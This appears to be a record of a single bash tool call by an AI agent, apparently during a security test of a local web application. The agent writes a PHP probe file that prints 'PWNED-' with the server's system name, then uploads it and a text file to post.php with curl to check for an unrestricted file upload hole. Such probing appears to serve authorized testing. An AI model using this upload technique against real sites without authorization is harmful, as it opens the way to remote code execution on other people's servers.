# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"cd /tmp \u0026\u0026 printf 'HELLO-UPLOAD-TEST\\n' \u003e up_test.txt \u0026\u0026 printf '\u003c?php echo \"PWNED-\".php_uname(); ?\u003e' \u003e up_test.php \u0026\u0026 echo '=== TXT UPLOAD ===' \u0026\u0026 curl -s -i -F 'name=tester' -F 'email=t@e.st' -F 'articleFile=@/tmp/up_test.txt;filename=up_test.txt' http://127.0.0.1:32937/post.php | head -60 \u0026\u0026 echo '=== PHP UPLOAD ===' \u0026\u0026 curl -s -i -F 'name=tester2' -F 'email=t@e.st' -F 'articleFile=@/tmp/up_test.php;filename=up_test.php' http://127.0.0.1:32937/post.php | head -60","timeout":30},"identifier":"test_upload_behavior"}
```

